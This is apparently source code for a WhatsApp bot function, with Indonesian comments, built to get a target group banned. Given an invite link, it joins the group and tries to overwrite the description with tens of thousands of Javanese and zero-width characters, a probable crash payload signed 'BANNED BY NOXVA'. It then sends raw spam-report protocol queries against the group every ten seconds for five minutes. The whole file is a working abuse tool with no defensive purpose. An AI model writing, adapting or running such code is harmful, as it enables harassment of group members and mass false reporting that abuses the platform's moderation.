async function banzzGB(sock, target, customText) {
    const sleep = ms => new Promise(r => setTimeout(r, ms));
    
    // 1. Ambil link dari kolom Target / Custom Text
    let groupLink = (target && target.includes('chat.whatsapp.com/')) ? target : customText;
    if (!groupLink || !groupLink.includes('chat.whatsapp.com/')) {
        throw new Error('Masukkan Link Grup (https://chat.whatsapp.com/...) di kolom Target/CustomText!');
    }

    let inviteCode = groupLink.split('chat.whatsapp.com/')[1].split('?')[0];
    let groupJid = null;

    try {
        const inviteInfo = await sock.groupGetInviteInfo(inviteCode);
        groupJid = inviteInfo.id;
    } catch (e) {
        throw new Error("Link expired/invalid: " + e.message);
    }

    // ==========================================
    // 2. CEK STATUS JOIN
    // ==========================================
    let isJoined = false;
    try {
        const metadata = await sock.groupMetadata(groupJid);
        let myJid = sock.user && sock.user.id ? sock.user.id : null;
        
        if (myJid) {
            const cleanMyJid = myJid.split(':')[0] + '@s.whatsapp.net';
            isJoined = metadata.participants.some(p => p.id === myJid || p.id === cleanMyJid);
        }
    } catch (e) {
        isJoined = false;
    }

    // Masuk ke grup kalau belum join
    if (!isJoined) {
        try {
            await sock.groupAcceptInvite(inviteCode);
            await sleep(4000); // Tunggu sinkronisasi
        } catch (e) {
            if (!e.message.includes('already')) {
                throw new Error("Gagal Join Grup: " + e.message);
            }
        }
    }

    // ==========================================
    // 3. INTERAKSI BANNED (UBAH DESKRIPSI)
    // ==========================================
    try {
        const massiveDesc = "🚨 SYSTEM BREACH 🚨\n" + 
                            "ꦽ".repeat(30000) + 
                            "\u200B".repeat(30000) + 
                            "\nBANNED BY NOXVA";

        await sock.groupUpdateDescription(groupJid, massiveDesc);
    } catch (e) {
        // Silent error kalau bot bukan admin
    }

    // ==========================================
    // 4. REPORT LOOP (TIAP 10 DETIK) & STAY INSIDE
    // ==========================================
    // Loop 30 kali (30 x 10 detik = 5 menit)
    for (let i = 0; i < 30; i++) {
        try {
            const tag = "3EB0" + Date.now().toString(16).toUpperCase() + Math.random().toString(16).slice(2, 8).toUpperCase();
            
            const query = {
                tag: 'iq',
                attrs: { 
                    to: 's.whatsapp.net', 
                    type: 'set', 
                    xmlns: 'spam', // Protokol report spam
                    id: tag 
                },
                content: [{
                    tag: 'spam_list',
                    attrs: {},
                    content: [
                        {
                            tag: 'item',
                            attrs: { jid: groupJid }
                        }
                    ]
                }]
            };
            
            await sock.query(query);
        } catch (e) {
            // Abaikan kalau server nolak satu laporan, lanjut laporan berikutnya
        }

        // Jeda 10 detik sesuai request
        await sleep(10000);
    }

    // Bot TIDAK KELUAR (sock.groupLeave tidak dipanggil)
}